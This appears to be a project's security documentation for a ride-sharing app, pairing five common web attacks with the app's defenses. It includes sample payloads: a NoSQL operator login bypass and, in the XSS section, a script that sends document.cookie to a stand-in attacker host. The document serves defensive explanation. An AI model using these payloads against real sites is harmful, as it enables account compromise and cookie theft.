# Example Attacks & Defenses

This document outlines how SecureRide prevents common web application attacks.

## 1. NoSQL Injection
**Attack**: An attacker tries to bypass login by sending a NoSQL operator instead of a password.
```json
{
  "email": "admin@example.com",
  "password": { "$gt": "" }
}
```
**Defense**: 
1. **Joi Validation**: The Joi schema strictly requires `password` to be a string. It will reject the object.
2. **Mongo Sanitize**: Even if validation was bypassed, `express-mongo-sanitize` strips the `$` character, rendering the payload useless (`{ "gt": "" }`).

## 2. Insecure Direct Object Reference (IDOR)
**Attack**: A rider fetches their ride (`GET /api/rider/rides/123`), notices the ID is sequential, and increments it (`GET /api/rider/rides/124`) to view another user's ride.
**Defense**: 
1. **UUIDs**: We use UUIDv4 (e.g., `550e8400-e29b-41d4-a716-446655440000`) instead of sequential IDs, making enumeration mathematically impossible.
2. **Ownership Check**: The `checkRideOwnership` middleware runs on the request, queries the DB, and verifies `ride.riderId === req.user.id`. If false, it returns a `403 Forbidden` and logs a critical `IDOR_ATTEMPT` audit event.

## 3. Account Takeover via Brute Force
**Attack**: A script attempts thousands of passwords against a known user's email.
**Defense**: 
1. **Rate Limiting**: `authLimiter` restricts the IP to 5 requests per 15 minutes.
2. **Account Lockout**: If the attacker distributes the attack across multiple IPs, the `loginAttempts` counter on the `User` model increments. At 5 failures, `lockUntil` is set, locking the account for 15 minutes regardless of the attacking IP.

## 4. Elevation of Privilege
**Attack**: A logged-in rider takes their JWT and tries to access a driver-only endpoint (`GET /api/driver/available-rides`).
**Defense**: 
The `rbac('driver')` middleware decodes the JWT, finds `req.user.role === 'rider'`, and immediately blocks the request with `403 Forbidden`, logging an `UNAUTHORIZED_ACCESS_ATTEMPT`.

## 5. Cross-Site Scripting (Stored XSS)
**Attack**: A rider sets their pickup address to `<script>fetch('http://hacker.com/steal?c='+document.cookie)</script>`.
**Defense**:
1. **Backend Sanitization**: The `sanitizeInput` middleware uses `sanitize-html` to strip the `<script>` tags entirely before saving to the DB.
2. **Frontend Sanitization**: The React frontend uses `DOMPurify` (via our `sanitizeData` utility) before rendering any user-generated string.
3. **CSP**: Helmet sets a Content-Security-Policy that restricts script execution to `'self'`, preventing inline scripts from running.
